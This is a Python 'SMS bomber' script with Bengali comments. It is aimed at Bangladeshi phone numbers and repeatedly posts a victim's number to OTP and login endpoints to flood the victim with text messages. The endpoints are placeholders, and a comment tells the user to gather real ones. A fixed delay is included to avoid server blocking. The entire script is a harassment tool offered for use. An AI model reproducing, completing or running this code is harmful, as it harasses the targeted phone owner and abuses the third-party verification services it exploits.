import requests
import time
import os

# স্ক্রিন পরিষ্কার করার জন্য
os.system('clear')

def banner():
    print("""
    ###############################
    #      MY CUSTOM BOMBER       #
    #    Target: Bangladesh Only  #
    ###############################
    """)

def start_bombing():
    banner()
    # ইনপুট নেওয়ার সময় নির্দেশ দেওয়া
    target = input("Enter Target Number (e.g. 017xxxxxxxx): ")
    amount = int(input("Enter Amount: "))
    # সার্ভার ব্লক এড়াতে ২ সেকেন্ড ডিলে ডিফল্ট রাখা হয়েছে
    delay = 2 

    # এখানে বাংলাদেশের কিছু ডামি API লিঙ্ক দেওয়া হলো (আপনাকে রিয়েল API সংগ্রহ করতে হবে)
    api_list = [
        "https://example-site1.com.bd/api/send-otp",
        "https://example-site2.com.bd/api/login"
    ]

    print("\nBombing Started...\n")
    
    for i in range(amount):
        try:
            # API রিকোয়েস্ট পাঠানোর ফরম্যাট
            # এটি সাইট ভেদে ভিন্ন হয় (requests.post বা requests.get)
            for url in api_list:
                response = requests.post(url, data={'phone': target}, timeout=5)
            
            print(f"[{i+1}] SMS Sent successfully!")
            time.sleep(delay) 
        except Exception as e:
            # কোনো এরর আসলে সেটি দেখাবে
            print(f"Error at SMS {i+1}: Check Internet or API")

    print("\nTask Completed!")

if __name__ == "__main__":
    start_bombing()
    